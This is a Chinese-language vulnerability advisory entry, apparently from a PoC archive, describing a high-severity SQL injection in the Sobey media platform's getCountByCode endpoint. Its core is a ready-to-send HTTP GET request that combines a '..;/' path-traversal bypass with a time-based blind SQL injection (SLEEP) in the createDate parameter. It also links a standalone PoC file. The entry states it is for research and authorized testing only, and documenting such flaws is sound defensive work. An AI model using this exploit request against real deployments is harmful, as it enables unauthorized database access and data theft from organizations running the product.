---
title: 索贝融媒体getCountByCode存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 索贝
product: 索贝融媒体
published: '2025-08-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9963.html
biupoc_url: https://poc.biu.life/ti/8H3imU30bvap9_tqC77yKx4XTq5QWtv7lf-MV9zHYtcuUwzbJ5ykzVO4KkN93u4OEBB8n7Gayg_Y447ldpS_OVYaVxSi06ZXKkocbrM
references:
- https://mrxn.net/jswz/sobey-getCountByCode-sqli.html
- https://ddpoc.com/DVB-2025-9963.html
- https://cn-sec.com/archives/4407586.html
- https://cn-sec.com/archives/tag/%E7%B4%A2%E8%B4%9D%E8%9E%8D
- https://www.ddpoc.com/DVB-2025-9963.html
---

# 索贝融媒体getCountByCode存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8H3imU30bvap9_tqC77yKx4XTq5QWtv7lf-MV9zHYtcuUwzbJ5ykzVO4KkN93u4OEBB8n7Gayg_Y447ldpS_OVYaVxSi06ZXKkocbrM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：索贝融媒体
- **收录日期**：2025-08-20
- **PoC 状态**：Public

## 描述

索贝融媒体getCountByCode存在SQL注入漏洞，攻击者就能将恶意 SQL语句插入到原本预定的查询语句中，执行不该执行的数据库操作。

## PoC

```http
GET /sobey-mchEditor/js/..;/count/getCountByCode?createDate=1%27+AND+%28SELECT+6067+FROM+%28SELECT%28SLEEP%283%29%29%29ZuGP%29+AND+%27SlgF%27%3D%27SlgF&orderType=1&status=1&userCode=1&siteCode=1&token=1 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.93 Safari/537.36
```

独立文件：[`pocs/2025/2025_索贝融媒体getcountbycode存在sql注入漏洞.http`](../../pocs/2025/2025_索贝融媒体getcountbycode存在sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/sobey-getCountByCode-sqli.html
- https://ddpoc.com/DVB-2025-9963.html
- https://cn-sec.com/archives/4407586.html
- https://cn-sec.com/archives/tag/%E7%B4%A2%E8%B4%9D%E8%9E%8D
- https://www.ddpoc.com/DVB-2025-9963.html
